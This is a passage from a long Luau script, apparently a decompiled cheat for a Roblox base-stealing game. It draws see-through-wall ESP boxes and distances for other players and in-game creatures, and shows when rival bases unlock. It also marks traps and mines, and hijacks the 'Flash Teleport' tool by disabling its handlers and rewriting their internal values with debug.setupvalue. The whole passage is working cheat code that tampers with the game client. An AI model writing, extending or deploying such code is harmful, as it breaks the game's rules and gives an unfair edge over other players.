              tbl_156[k_66] = nil
            end
          end
          for k_67, el_206 in pairs(tbl_158) do
            if not tbl_162[k_67] then
              el_206:Disconnect()
              tbl_158[k_67] = nil
            end
          end
          for k_68, el_207 in pairs(tbl_160) do
            if not tbl_163[k_68] then
              for _, el_208 in ipairs(el_207) do
                el_208:Disconnect()
              end
              tbl_160[k_68] = nil
            end
          end
          fn_392()
        end
        local function fn_396()
          num_105 += 1
          flag_82 = false
          table.clear(tbl_156)
          for _, el_209 in pairs(tbl_158) do
            el_209:Disconnect()
          end
          for _, el_210 in pairs(tbl_160) do
            for _, el_211 in ipairs(el_210) do
              el_211:Disconnect()
            end
          end
          table.clear(tbl_160)
          for _, el_212 in ipairs(tbl_159) do
            local function fn_395()
              el_212:Disconnect()
            end
            fn_395()
          end
          table.clear(tbl_159)
          table.clear(tbl_157)
          table.clear(tbl_158)
          cf3 = nil
          plots2 = nil
          flag_80 = false
          clearPublicSlotBoxes()
          fn_383()
          fn_385()
        end
        local function fn_397()
          if not (running2 and flag_81 and plots2 and plots2.Parent) then
            return
          end
          fn_394(plots2)
        end
        onU7getpropertychangedsignalcframeconnect = function()
          local v_1151 = flag_82
          local v_1152
          if flag_82 then
            v_1152 = v_1151
          else
            v_1152 = not running2
          end
          if v_1152 or not flag_81 then
            return
          end
          flag_82 = true
          local v_1153 = num_105
          task.delay(0.2, function()
            if v_1153 ~= num_105 then
              return
            end
            flag_82 = false
            fn_397()
          end)
        end
        local function fn_398()
          plots2 = world2:FindFirstChild("Plots")
          if not plots2 then
            return
          end
          local onT66 = function(instance26)
            if instance26.Parent == plots2 then
              onU7getpropertychangedsignalcframeconnect()
              fn_387(instance26)
              return
            end
            local flag_86 = false
            local v_1154 = nil
            local v_1155 = instance26
            while v_1155 and v_1155 ~= plots2 do
              if v_1155.Name == "PlotSign" then
                onU7getpropertychangedsignalcframeconnect()
                return
              end
              if v_1155.Name == "Decorations" then
                flag_86 = true
              end
              local parent7 = v_1155.Parent
              if parent7 and parent7.Name == "AnimalPodiums" then
                v_1154 = v_1155
              end
              if v_1155.Name == "AnimalPodiums" then
                if instance26 == v_1155 then
                  fn_387(parent7)
                elseif
                  v_1154 and (instance26 == v_1154 or instance26.Name == "Base" or flag_86)
                then
                  local num_106 = tonumber(v_1154.Name)
                  if num_106 and tbl_152[num_106] then
                    fn_387(parent7, num_106)
                  end
                end
                return
              end
              if v_1155 == instance26 and v_1155.Name == "MainRoot" then
                fn_387(parent7)
                return
              end
              v_1155 = parent7
            end
          end
          fn_381(plots2.DescendantAdded:Connect(onT66))
          fn_381(plots2.DescendantRemoving:Connect(onT66))
          fn_394(plots2)
        end
        actions.setPublicSlotEsp = function(p_607)
          if p_607 and not flag_81 then
            flag_81 = true
            fn_382()
            fn_398()
          elseif not p_607 and flag_81 then
            flag_81 = false
            fn_396()
          end
        end
        actions.clearPublicSlotVisuals = function()
          clearPublicSlotBoxes()
          fn_383()
        end
        local v_1156 = trackConnection2
        local heartbeat14 = runService3.Heartbeat
        local connect16 = heartbeat14.Connect
        local publicSlots = profiler:Wrap("Public slots", function()
          if not running2 or settings.quickHide or not flag_81 then
            return
          end
          if settings.pubNextBaseESP and cf3 then
            fn_382()
            v_1134.CFrame = cf3
            v_1135.Enabled = true
          else
            fn_383()
          end
          if not settings.pubSlotESP then
            return
          end
          local pending = 0
          for key, job in pairs(tbl_155) do
            if pending >= 8 then
              break
            end
            if os.clock() >= job.ready then
              tbl_155[key] = nil
              pending += 1
              local plot = job.plot
              local podiums = plot and plot.Parent and plot:FindFirstChild("AnimalPodiums")
              local podium = podiums and podiums:FindFirstChild(tostring(job.index))
              local base = podium and podium:FindFirstChild("Base")
              if base and base:IsA("BasePart") then
                local slots = tbl_153[plot]
                if not slots then
                  slots = {}
                  tbl_153[plot] = slots
                end
                local record = slots[job.index]
                if not record then
                  local box = Instance.new("BoxHandleAdornment")
                  box.Adornee = base
                  box.AlwaysOnTop = true
                  box.ZIndex = 1
                  box.Transparency = 0.65
                  box.Size = Vector3.new(6, 0.25, 6)
                  box.Parent = actions.getHighlightFolder()
                  record = { box = box }
                  slots[job.index] = record
                end
                local prompt = base:FindFirstChildWhichIsA("ProximityPrompt", true)
                record.box.Color3 = prompt and prompt.Enabled and color10 or color11
                record.box.Visible = true
              end
              if tbl_154[plot] then
                tbl_154[plot][job.index] = nil
              end
            end
          end
          for plot, slots in pairs(tbl_153) do
            if not plot.Parent then
              for _, record in pairs(slots) do
                record.box:Destroy()
              end
              tbl_153[plot] = nil
            end
          end
        end, "elapsed")
        v_1156(connect16(heartbeat14, publicSlots))
      end
      fn_399()
      local tbl_165 = {}
      local tbl_166 = {}
      local tbl_167 = {}
      local function fn_400(p_608)
        if p_608:IsA("Model") then
          local v_1157 = tostring(p_608.Name):match("^(%d+)_Clone")
          if v_1157 then
            tbl_165[p_608] = true
            tbl_167[tonumber(v_1157)] = p_608
          end
        end
        if p_608.Name == "Trap" then
          tbl_166[p_608] = { "TRAP", Color3.fromRGB(255, 90, 90) }
        end
      end
      local function fn_401(p_609)
        tbl_165[p_609] = nil
        for k_69, el_213 in pairs(tbl_167) do
          if el_213 == p_609 then
            tbl_167[k_69] = nil
          end
        end
      end
      local function fn_404(p_610)
        local v_1158 = tbl_167[p_610]
        if v_1158 then
          local function fn_402()
            v_1158:Destroy()
          end
          fn_402()
        end
        tbl_167[p_610] = nil
        if v_1158 then
          tbl_165[v_1158] = nil
          local function fn_403()
            fn_379(v_1158, false)
          end
          fn_403()
        end
      end
      local onT312 = function(p_611)
        if tostring(p_611.Name):lower():find("subspacetripmine", 1, true) then
          local v_1159 = p_611
          tbl_166[v_1159] = { "MINE", Color3.fromRGB(190, 110, 255) }
        end
      end
      local function fn_405(p_612)
        for _, el_214 in ipairs(p_612:GetChildren()) do
          onT312(el_214)
        end
        trackConnection2(p_612.ChildAdded:Connect(onT312))
        trackConnection2(p_612.ChildRemoved:Connect(function(p_613)
          tbl_166[p_613] = nil
        end))
      end
      task.spawn(function()
        for _, el_215 in ipairs(world2:GetChildren()) do
          fn_400(el_215)
        end
      end)
      local toolsAdds = world2:FindFirstChild("ToolsAdds")
      if toolsAdds then
        fn_405(toolsAdds)
      end
      trackConnection2(world2.ChildAdded:Connect(function(p_614)
        fn_400(p_614)
        if p_614.Name == "ToolsAdds" then
          fn_405(p_614)
        end
      end))
      trackConnection2(world2.ChildRemoved:Connect(function(p_615)
        fn_401(p_615)
        tbl_166[p_615] = nil
      end))
      trackConnection2(players2.PlayerRemoving:Connect(function(p_616)
        fn_404(p_616.UserId)
      end))
      task.spawn(function()
        while running2 do
          task.wait(1)
          if settings.cloneESP then
            local function fn_406()
              for k_70 in pairs(tbl_167) do
                if not players2:GetPlayerByUserId(k_70) then
                  fn_404(k_70)
                end
              end
            end
            fn_406()
          end
        end
      end)
    end
    state2.espRed = Color3.fromRGB(255, 70, 70)
    state2.timerOpen = Color3.fromRGB(120, 255, 150)
    state2.espInvis = Color3.fromRGB(195, 135, 255)
    state2.baseTimerCache = {}
    state2.espAccum = 0
    state2.espIcons = {}
    state2.espBB = setmetatable({}, { __mode = "k" })
    state2.espWant = 0
    state2.espWantLines = 0
    state2.espWantIcons = 0
    state2.espWantInfo = false
    state2.espSizeCache = setmetatable({}, { __mode = "k" })
    actions.requestEspCapacity = function()
      local v_1160 = settings.boxMode
      local v_1161 = v_1160 == "Circle" and 32 or v_1160 == "3D" and 12
      local v_1162
      if v_1161 then
        v_1162 = v_1161
      else
        v_1162 = v_1160 == "Star" and 10
      end
      v_1162 = v_1162 or v_1160 == "Triangle" and 3
      if not v_1162 then
        v_1162 = (v_1160 == "2D" or v_1160 == "Square") and 4
      end
      v_1162 = v_1162 or 8
      local v_1163 = settings.brainrotBoxMode
      local v_1164 = v_1163 == "Circle" and 32 or v_1163 == "3D" and 12
      local v_1165
      if v_1164 then
        v_1165 = v_1164
      else
        v_1165 = v_1163 == "Star" and 10
      end
      v_1165 = v_1165
        or v_1163 == "Triangle" and 3
        or (v_1163 == "2D" or v_1163 == "Square") and 4
        or 8
      if not (v_1162 < v_1165) then
        v_1165 = v_1162
      end
      if state2.espWantLines < v_1165 then
        state2.espWantLines = v_1165
      end
      local v_1166 = settings.playerAttrs and 4 or 0
      if state2.espWantIcons < v_1166 then
        state2.espWantIcons = v_1166
      end
      state2.espWantInfo = true
      if state2.espWant < 24 then
        state2.espWant = 24
      end
    end
    task.spawn(function()
      task.wait(2)
      while running2 do
        if state2.espWant > 0 then
          actions.allocateEspPool()
        end
        task.wait(0.15)
      end
    end)
    do
      local renderStepped2 = runService3.RenderStepped
      local connect17 = renderStepped2.Connect
      local espWasActive = false
      local renderEsp = profiler:Wrap("ESP render", function(delta)
        if not running2 then
          return
        end
        local espActive = not settings.quickHide and (settings.eSPPlayer or settings.eSPBrainrot)
        if not espActive then
          if espWasActive then
            espWasActive = false
            for _, entry in ipairs(tbl_144) do
              for _, line in ipairs(entry.lines) do
                line.Visible = false
              end
              entry.name.Visible = false
              entry.info.Visible = false
            end
          end
          return
        end
        espWasActive = true
        state2.espAccum = (state2.espAccum or 0) + (delta or 0)
        if state2.espAccum < 0.03 then
          return
        end
        state2.espAccum = 0
        local camera = actions.updateEspCamera()
        if not camera then
          return
        end
        for _, entry in ipairs(tbl_144) do
          for _, line in ipairs(entry.lines) do
            line.Visible = false
          end
          entry.name.Visible = false
          entry.info.Visible = false
        end
        local targets = {}
        if settings.eSPPlayer then
          for _, player in ipairs(state2.cachedPlayers or players2:GetPlayers()) do
            if player ~= localPlayer2 and player.Character then
              targets[#targets + 1] = {
                model = player.Character,
                name = settings.useDisplay and player.DisplayName or player.Name,
                kind = "Player",
                player = player,
              }
            end
          end
        end
        if settings.eSPBrainrot then
          for _, animal in ipairs(state2.brainrots or {}) do
            local model = actions.getAnimalModel(animal)
            if model then
              targets[#targets + 1] = {
                model = model,
                name = animal.displayName or model.Name,
                kind = "Brainrot",
                data = animal,
              }
            end
          end
        end
        if #targets > #tbl_144 then
          state2.espWant = #targets
          actions.allocateEspPool()
        end
        for index, target in ipairs(targets) do
          local entry = tbl_144[index]
          if not entry then
            break
          end
          local minimum, maximum = actions.getEspBounds(target.model)
          if minimum and maximum then
            local color = target.kind == "Player" and (state2.espRed or CarbonTheme.Accent) or CarbonTheme.Accent2
            local showName = target.kind == "Player" and settings.playerName
              or target.kind == "Brainrot" and settings.brainrotName
            local showDistance = target.kind == "Player" and settings.playerMeters
              or target.kind == "Brainrot" and settings.brainrotMeters
            local showBox = target.kind == "Player" and settings.playerBox
              or target.kind == "Brainrot" and settings.brainrotBox
            local center = Vector2.new((minimum.X + maximum.X) / 2, minimum.Y)
            entry.name.Text = target.name
            entry.name.Color = color
            entry.name.Position = center - Vector2.new(0, 18)
            entry.name.Visible = showName == true
            local root = actions.getCharacterRoot()
            if showDistance and root then
              local pivot = target.model:IsA("Model") and target.model:GetPivot().Position
                or target.model.Position
              entry.info.Text = string.format("%.0f m", (pivot - root.Position).Magnitude)
              entry.info.Color = color
              entry.info.Position = Vector2.new(center.X, maximum.Y + 2)
              entry.info.Visible = true
            end
            if showBox then
              local mode = target.kind == "Player" and settings.boxMode or settings.brainrotBoxMode
              local points = {}
              if mode == "Circle" or mode == "Star" or mode == "Triangle" then
                local count = mode == "Circle" and 32 or mode == "Star" and 10 or 3
                local midpoint = (minimum + maximum) / 2
                local radius = (maximum - minimum) / 2
                for corner = 0, count - 1 do
                  local angle = -math.pi / 2 + corner / count * math.pi * 2
                  local scale = mode == "Star" and corner % 2 == 1 and 0.45 or 1
                  points[#points + 1] = Vector2.new(
                    midpoint.X + math.cos(angle) * radius.X * scale,
                    midpoint.Y + math.sin(angle) * radius.Y * scale
                  )
                end
              else
                points = {
                  minimum,
                  Vector2.new(maximum.X, minimum.Y),
                  maximum,
                  Vector2.new(minimum.X, maximum.Y),
                }
              end
              while #entry.lines < #points do
                entry.lines[#entry.lines + 1] = actions.createEspLine(1)
              end
              for edge = 1, #points do
                local line = entry.lines[edge]
                line.From = points[edge]
                line.To = points[edge % #points + 1]
                line.Color = color
                line.Visible = true
              end
            end
          end
        end
      end, "elapsed")
      trackConnection2(connect17(renderStepped2, renderEsp))
    end
    do
      local v_1167 = nil
      local tbl_168 = {}
      local flag_87 = false
      local flag_88 = false
      local v_1168 = nil
      local v_1169 = nil
      local function fn_408()
        for idx_67 = #tbl_168, 1, -1 do
          local function fn_407()
            tbl_168[idx_67]:Disconnect()
          end
          fn_407()
          tbl_168[idx_67] = nil
        end
      end
      state2.timerCleanup = function()
        flag_88 = true
        fn_408()
      end
      local function fn_409(p_617)
        if p_617 >= 60 then
          return string.format("%d:%02d", p_617 // 60, p_617 % 60)
        end
        return p_617 .. "s"
      end
      local function fn_410(p_618)
        if not (p_618.rt and p_618.rt.Parent) then
          return 3, "UNLOCKED"
        end
        if not p_618.rt.Visible then
          return 3, "UNLOCKED"
        end
        local v_1170 = tonumber(tostring(p_618.rt.Text):match("(%d+)")) or 0
        if p_618.dl and p_618.dl.Visible then
          return 2, "RELOCK IN  " .. fn_409(v_1170)
        end
        return 1, "LOCKED  " .. fn_409(v_1170)
      end
      actions.baseTimers = function()
        local tbl_169 = {}
        if v_1167 then
          local tbl_170 = {}
          local tbl_171 = {}
          for _, el_216 in ipairs(v_1167) do
            if el_216.main.Parent then
              local rec_65 = tbl_170[el_216.plot]
              if not rec_65 then
                rec_65 = { mine = el_216.mine, rows = {} }
                tbl_170[el_216.plot] = rec_65
                tbl_171[#tbl_171 + 1] = rec_65
              end
              local v_1171, v_1172 = fn_410(el_216)
              rec_65.rows[#rec_65.rows + 1] = { e = el_216, col = v_1171, txt = v_1172 }
            end
          end
          for _, el_217 in ipairs(tbl_171) do
            local v_1173 = el_217.rows[1]
            local flag_89 = v_1173 ~= nil
            for idx_68 = 2, #el_217.rows do
              if el_217.rows[idx_68].txt ~= v_1173.txt then
                flag_89 = false
                break
              end
            end
            if flag_89 then
              if settings._24102418f5a7 then
                for _, el_218 in ipairs(el_217.rows) do
                  tbl_169[#tbl_169 + 1] = {
                    part = el_218.e.main,
                    text = el_218.txt,
                    col = el_218.col,
                    mine = el_217.mine,
                    floor = el_218.e.floor,
                    solo = true,
                  }
                end
              else
                tbl_169[#tbl_169 + 1] = {
                  part = v_1173.e.main,
                  text = v_1173.txt,
                  col = v_1173.col,
                  mine = el_217.mine,
                  floor = v_1173.e.floor,
                  solo = true,
                }
              end
            else
              for _, el_219 in ipairs(el_217.rows) do
                local floor8 = el_219.e.floor
                tbl_169[#tbl_169 + 1] = {
                  part = el_219.e.main,
                  text = (floor8 and "F" .. floor8 .. "  " or "") .. el_219.txt,
                  col = el_219.col,
                  mine = el_217.mine,
                  floor = floor8,
                }
              end
            end
          end
        end
        state2.baseTimerCache = tbl_169
        if actions.timerBoards then
          actions.timerBoards()
        end
        if state2.timerHudPush then
          state2.timerHudPush()
        end
      end
      actions.baseTimers = profiler:Wrap("Base timers", actions.baseTimers, "elapsed")
      local onT36getpropertychangedsignalt37connect = function()
        if flag_87 or not running2 then
          return
        end
        flag_87 = true
        task.defer(function()
          flag_87 = false
          if running2 then
            actions.baseTimers()
          end
        end)
      end
      local function fn_411(p_619, p_620)
        if not p_619 then
          return
        end
        tbl_168[#tbl_168 + 1] =
          p_619:GetPropertyChangedSignal(p_620):Connect(onT36getpropertychangedsignalt37connect)
      end
      local flag_90 = false
      local onT10getpropertychangedsignaltextconnect = function()
        local v_1174 = flag_90
        local v_1175
        if flag_90 then
          v_1175 = v_1174
        else
          v_1175 = not running2
        end
        if v_1175 or flag_88 then
          return
        end
        flag_90 = true
        task.delay(0.2, function()
          flag_90 = false
          if running2 and not flag_88 then
            actions.timerRebuild()
          end
        end)
      end
      actions.timerRebuild = function()
        if not running2 or flag_88 then
          return
        end
        fn_408()
        v_1168 = settings.baseESP and settings.baseTimerESP
        v_1169 = settings._24102418f5a7
        if not v_1168 then
          v_1167 = nil
          state2.baseTimerCache = {}
          if actions.timerBoards then
            actions.timerBoards()
          end
          if state2.timerHudPush then
            state2.timerHudPush()
          end
          return
        end
        local tbl_172 = {}
        for _, el_220 in ipairs(plots:GetChildren()) do
          local plotSign6 = el_220:FindFirstChild("PlotSign")
          plotSign6 = plotSign6 and plotSign6:FindFirstChild("SurfaceGui")
          plotSign6 = plotSign6 and plotSign6:FindFirstChild("Frame")
          plotSign6 = plotSign6 and plotSign6:FindFirstChild("TextLabel")
          if plotSign6 and plotSign6:IsA("TextLabel") then
            tbl_168[#tbl_168 + 1] =
              plotSign6:GetPropertyChangedSignal("Text"):Connect(onT10getpropertychangedsignaltextconnect)
          end
          local v_1176 = actions.getPlotOwner(el_220)
          if v_1176 then
            local v_1177 = actions.isLocalOwner(v_1176)
            local purchases = el_220:FindFirstChild("Purchases")
            local unlock2 = el_220:FindFirstChild("Unlock")
            local tbl_173 = nil
            if unlock2 then
              tbl_173 = {}
              for _, el_221 in ipairs(unlock2:GetChildren()) do
                local unlockBase2 = el_221:FindFirstChild("UnlockBase")
                if unlockBase2 then
                  tbl_168[#tbl_168 + 1] = unlockBase2
                    :GetAttributeChangedSignal("Floor")
                    :Connect(onT10getpropertychangedsignaltextconnect)
                end
                if el_221:IsA("BasePart") then
                  tbl_168[#tbl_168 + 1] = el_221
                    :GetPropertyChangedSignal("CFrame")
                    :Connect(onT10getpropertychangedsignaltextconnect)
                end
                unlockBase2 = unlockBase2 and tonumber(unlockBase2:GetAttribute("Floor"))
                if unlockBase2 and el_221:IsA("BasePart") then
                  tbl_173[#tbl_173 + 1] = { y = el_221.Position.Y, f = unlockBase2 }
                end
              end
              if #tbl_173 == 0 then
                tbl_173 = nil
              end
            end
            if purchases then
              for _, el_222 in ipairs(purchases:GetChildren()) do
                if el_222:IsA("Model") then
                  local main3 = el_222:FindFirstChild("Main")
                  local v_1178 = main3 and main3:FindFirstChild("BillboardGui")
                  local v_1179 = v_1178 and v_1178:FindFirstChild("RemainingTime")
                  if v_1179 and main3 and main3:IsA("BasePart") then
                    tbl_168[#tbl_168 + 1] = main3
                      :GetPropertyChangedSignal("CFrame")
                      :Connect(onT10getpropertychangedsignaltextconnect)
                    local f2 = nil
                    if tbl_173 then
                      local huge16 = math.huge
                      f2 = nil
                      for _, el_223 in ipairs(tbl_173) do
                        local v_1180 = math.abs(el_223.y - main3.Position.Y)
                        if v_1180 < huge16 then
                          f2 = el_223.f
                          huge16 = v_1180
                        end
                      end
                    end
                    local rec_66 = {
                      plot = el_220,
                      main = main3,
                      rt = v_1179,
                      floor = f2,
                      mine = v_1177,
                      lk = v_1178:FindFirstChild("Locked"),
                      dl = v_1178:FindFirstChild("Delay"),
                    }
                    fn_411(v_1179, "Text")
                    fn_411(v_1179, "Visible")
                    fn_411(rec_66.lk, "Visible")
                    fn_411(rec_66.dl, "Visible")
                    tbl_172[#tbl_172 + 1] = rec_66
                  end
                end
              end
            end
          end
        end
        table.sort(tbl_172, function(p_621, p_622)
          return p_621.main.Position.Y < p_622.main.Position.Y
        end)
        v_1167 = tbl_172
        actions.baseTimers()
      end
      actions.timerRebuild = profiler:Wrap("Timer rebuild", actions.timerRebuild, "elapsed")
      state2.timerRestructure = onT10getpropertychangedsignaltextconnect
      local rec_67 = {
        Purchases = true,
        Unlock = true,
        PlotSign = true,
        Main = true,
        BillboardGui = true,
        RemainingTime = true,
        Locked = true,
        Delay = true,
        UnlockBase = true,
        SurfaceGui = true,
        Frame = true,
        TextLabel = true,
      }
      local onS1 = function(parent8)
        local v_1181 = flag_88 or not running2
        if not v_1181 then
          v_1181 = not (settings.baseESP and settings.baseTimerESP)
        end
        if v_1181 then
          return
        end
        local parent9 = parent8.Parent
        if parent9 == plots then
          onT10getpropertychangedsignaltextconnect()
          return
        end
        if
          not (rec_67[parent8.Name] or parent9 and (parent9.Name == "Purchases" or parent9.Name == "Unlock"))
        then
          return
        end
        while parent8 and parent8 ~= plots do
          if parent8.Name == "Purchases" or parent8.Name == "Unlock" or parent8.Name == "PlotSign" then
            onT10getpropertychangedsignaltextconnect()
            return
          end
          parent8 = parent8.Parent
        end
      end
      trackConnection2(plots.DescendantAdded:Connect(onS1))
      trackConnection2(plots.DescendantRemoving:Connect(onS1))
      task.spawn(function()
        task.wait(1)
        while running2 and not flag_88 do
          if v_1168 ~= (settings.baseESP and settings.baseTimerESP) then
            onT10getpropertychangedsignaltextconnect()
          elseif v_1169 ~= settings._24102418f5a7 then
            v_1169 = settings._24102418f5a7
            onT36getpropertychangedsignalt37connect()
          end
          task.wait(1)
        end
      end)
    end
    state2.unstretch = function()
      if not state2.stretchLast then
        return
      end
      state2.stretchLast = nil
      local function fn_412()
        camera3.CFrame = camera3.CFrame:Orthonormalize()
      end
      fn_412()
    end
    state2.cleanCam = function()
      local getCFrame = function()
        return camera3.CFrame:Orthonormalize()
      end
      return getCFrame() or camera3.CFrame
    end
    state2.findFlash = function()
      local character49 = localPlayer2.Character
      local v_1182 = character49 and character49:FindFirstChild("Flash Teleport")
      if v_1182 then
        return v_1182, true
      end
      local backpack12 = localPlayer2:FindFirstChildOfClass("Backpack")
      backpack12 = backpack12 and backpack12:FindFirstChild("Flash Teleport")
      if backpack12 then
        return backpack12, false
      end
      return nil, false
    end
    state2.flashSeen = {}
    state2.flashScan = function()
      if state2.flashDead then
        return
      end
      if
        type(v_330) ~= "function"
        or type(v_331) ~= "function"
        or not debug
        or type(debug.setupvalue) ~= "function"
      then
        state2.flashDead = true
        return
      end
      local v_1183 = state2.findFlash()
      if not v_1183 then
        return
      end
      if state2.flashTool ~= v_1183 then
        state2.flashTool = v_1183
        state2.flashFns = {}
        state2.flashWrapped = false
      end
      local v_1184 = v_330(v_1183.Activated)
      if type(v_1184) ~= "table" then
        return
      end
      for _, el_224 in ipairs(v_1184) do
        local v_1185 = el_224.Function
        if v_1185 and not state2.flashSeen[v_1185] then
          local v_1186 = v_331(v_1185)
          local str_46 = "table"
          if type(v_1186) == str_46 then
            local v_1187 = nil
            for _, el_225 in pairs(v_1186) do
              local v_1188 = type(el_225) == "table"
              if v_1188 then
                local str_47 = "function"
                v_1188 = type(rawget(el_225, "Compute")) == str_47
              end
              if v_1188 and type(rawget(el_225, "BuildComputeParams")) == "function" then
                v_1187 = el_225
                break
              else
                v_1187 = nil
              end
            end
            if v_1187 then
              state2.flashSeen[v_1185] = true
              state2.flashShared = v_1187
              state2.flashFns[#state2.flashFns + 1] = v_1185
              local function fn_413()
                el_224:Disable()
              end
              fn_413()
            end
          end
        end
      end
      if state2.flashWrapped or #state2.flashFns == 0 then
        return
      end
      state2.flashWrapped = true
      trackConnection2(v_1183.Activated:Connect(function()
        local v_1189 = nil
        local v_1190 = nil
        local function fn_414()
          v_1189 = state2.flashShared.BuildComputeParams(localPlayer2, state2.cleanCam())
          if v_1189 then
            v_1190 = state2.flashShared.Compute(v_1189)
          end
        end
        fn_414()
        for _, el_226 in ipairs(state2.flashFns) do
          if v_1189 and v_1190 then
            local function fn_415()
              local v_1191 = v_331(el_226)
              local str_48 = "table"
              if type(v_1191) == str_48 then
                for k_71, el_227 in pairs(v_1191) do
                  if
                    type(el_227) == "table"
                    and rawget(el_227, "Params") ~= nil
                    and rawget(el_227, "Result") ~= nil
                  then
                    debug.setupvalue(el_226, k_71, { Params = v_1189, Result = v_1190 })
                    break
                  end
                end
              end
            end
            fn_415()
          end
          el_226()
        end
      end))
    end
    state2.flashColors = setmetatable({}, { __mode = "k" })
    actions._cf345 = function()
      state2.unstretch()
      local fovOriginal2 = state2.fovOriginal
      if fovOriginal2 then
        local function fn_416()
          fovOriginal2.camera.FieldOfView = fovOriginal2.value
        end
        fn_416()
        state2.fovOriginal = nil
      end
    end
    actions._cf346 = function(p_623)
      if not p_623 then
        return
      end
      actions._cf345()
      for k_72, el_228 in pairs(state2.flashColors) do
        if k_72.Parent then
          local function fn_417()
            k_72.Color = el_228
          end
          fn_417()
        end
      end
      table.clear(state2.flashColors)
    end
    state2.ghostBlue = Color3.fromRGB(0, 200, 255)
    state2.ghostRed = Color3.fromRGB(255, 0, 0)
    state2.ghostClear = function()
      state2.ghostFn = nil
      state2.ghostModel = nil
      state2.ghostTool = nil
      state2.ghostU7 = nil
    end
    state2.flashGhostFix = function()
      local v_1192, v_1193 = state2.findFlash()
      if not v_1192 or not v_1193 then
        if state2.ghostFn then
          state2.ghostClear()
        end
        return
      end
      if state2.ghostFn then
        if state2.ghostTool == v_1192 and state2.ghostModel and state2.ghostModel.Parent then
          return
        end
        state2.ghostClear()
      end
      if state2.flashDead then
        return
      end
      local flag_91 = true
      local v_1194 = v_330(runService3.RenderStepped)
      if not flag_91 or type(v_1194) ~= "table" then
        return
      end
      for _, el_229 in ipairs(v_1194) do
        local v_1195 = el_229.Function
        if v_1195 and el_229.Enabled then
          local v_1196 = v_331(v_1195)
          if type(v_1196) == "table" then
            local v_1197 = nil
            local v_1198 = nil
            local v_1199 = nil
            for idx_69 = 1, 8 do
              local v_1200 = v_1196[idx_69]
              if
                type(v_1200) == "table"
                and type(rawget(v_1200, "Compute")) == "function"
                and type(rawget(v_1200, "BuildComputeParams")) == "function"
              then
                v_1197 = v_1200
              else
                local str_49 = "Instance"
                if typeof(v_1200) == str_49 then
                  if v_1200:IsA("Model") and v_1200.Name == "Ghost" then
                    v_1198 = v_1200
                  elseif v_1200:IsA("Tool") then
                    v_1199 = v_1200
                  end
                end
              end
            end
            if v_1197 and v_1198 and v_1199 == v_1192 then
              local v_1201 = nil
              for idx_70 = 1, 8 do
                local v_1202 = v_1196[idx_70]
                if v_1202 == nil then
                  v_1201 = idx_70
                  break
                elseif
                  type(v_1202) == "table"
                  and rawget(v_1202, "Params") ~= nil
                  and rawget(v_1202, "Result") ~= nil
                then
                  v_1201 = idx_70
                  break
                else
                  v_1201 = nil
                end
              end
              if v_1201 then
                local function fn_418()
                  el_229:Disable()
                end
                fn_418()
                state2.flashShared = v_1197
                state2.ghostFn = v_1195
                state2.ghostU7 = v_1201
                state2.ghostModel = v_1198
                state2.ghostTool = v_1192
                return
              end
              continue
            end
            continue
          end
        end
      end
    end
    do
      local renderStepped3 = runService3.RenderStepped
      local connect18 = renderStepped3.Connect
      local flashPreview = profiler:Wrap("Flash preview", function()
        if not running2 then
          return
        end
        local ghostFn2 = state2.ghostFn
        local ghostModel2 = state2.ghostModel
        local ghostTool2 = state2.ghostTool
        if not ghostFn2 or not ghostModel2 or not ghostTool2 then
          return
        end
        local function fn_419()
          local v_1203 = ghostTool2:GetAttribute("CooldownUntil")
          if v_1203 and workspace:GetServerTimeNow() < v_1203 then
            ghostModel2.Parent = nil
          else
            ghostModel2.Parent = workspace
          end
          local v_1204 = state2.flashShared.BuildComputeParams(localPlayer2, state2.cleanCam())
          local flag_92 = false
          if v_1204 then
            local v_1205 = state2.flashShared.Compute(v_1204)
            flag_92 = v_1205.Valid
            ghostModel2:PivotTo(v_1205.CFrame)
            debug.setupvalue(ghostFn2, state2.ghostU7, { Params = v_1204, Result = v_1205 })
          end
          flag_92 = flag_92 and state2.ghostBlue or state2.ghostRed
          for _, el_230 in ipairs(ghostModel2:GetDescendants()) do
            if el_230:IsA("BasePart") and not settings.quickHide then
              if not state2.flashColors[el_230] then
                state2.flashColors[el_230] = el_230.Color
              end
              el_230.Color = flag_92
            end
          end
        end
        fn_419()
      end, "elapsed")
      trackConnection2(connect18(renderStepped3, flashPreview))
    end
    state2.scaleNames = {
      "BodyWidthScale",
      "BodyHeightScale",
      "BodyDepthScale",
      "HeadScale",
      "BodyProportionScale",
      "BodyTypeScale",
    }
    state2.scaleProps = {
      BodyWidthScale = "WidthScale",
      BodyHeightScale = "HeightScale",
      BodyDepthScale = "DepthScale",
      HeadScale = "HeadScale",
      BodyProportionScale = "ProportionScale",
      BodyTypeScale = "BodyTypeScale",
    }
    state2.scaleBlend = { BodyProportionScale = true, BodyTypeScale = true }
    state2.scaleFix = function()
      local character50 = localPlayer2.Character
      local v_1206 = character50 and character50:FindFirstChildOfClass("Humanoid")
      if not v_1206 then
        state2.scaleChar = nil
        state2.scaleBase = nil
        return
      end
      if state2.scaleChar ~= character50 then
        state2.scaleChar = character50
        state2.scaleBase = nil
      end
      if not state2.scaleBase then
        local getGetAppliedDescription = function()
          return v_1206:GetAppliedDescription()
        end
        local v_1207 = getGetAppliedDescription()
        if type(v_1207) ~= "userdata" then
          return
        end
        local tbl_174 = {}
        for _, el_231 in ipairs(state2.scaleNames) do
          local v_1208 = v_1207[state2.scaleProps[el_231]]
          local str_50 = "number"
          if type(v_1208) ~= str_50 or v_1208 ~= v_1208 then
            return
          end
          tbl_174[el_231] = v_1208
        end
        state2.scaleBase = tbl_174
      end
      local num_107 = tonumber(character50:GetAttribute("__HumanoidScale")) or 1
      if num_107 <= 0 or num_107 ~= num_107 then
        num_107 = 1
      end
      for _, el_232 in ipairs(state2.scaleNames) do
        local v_1209 = state2.scaleBase[el_232]
        local num_108 = v_1206:FindFirstChild(el_232)
        if not num_108 then
          num_108 = Instance.new("NumberValue")
          num_108.Name = el_232
          num_108.Value = v_1209
          num_108.Parent = v_1206
        end
        if num_108:IsA("NumberValue") then
          local v_1210 = num_108:GetAttribute("OriginalValue")
          if type(v_1210) ~= "number" or math.abs(v_1210 - v_1209) > 1e-06 then
            num_108:SetAttribute("OriginalValue", v_1209)
          end
          local v_1211 = state2.scaleBlend[el_232] and v_1209 or v_1209 * num_107
          if math.abs(num_108.Value - v_1211) > 0.005 then
            num_108.Value = v_1211
          end
        end
      end
    end
    state2.scaleFix = profiler:Wrap("Character scale", state2.scaleFix, "elapsed")
    do
      local heartbeat15 = runService3.Heartbeat
      local connect19 = heartbeat15.Connect
      local flashScan2 = profiler:Wrap("Flash scan", function()
        if not running2 then
          return
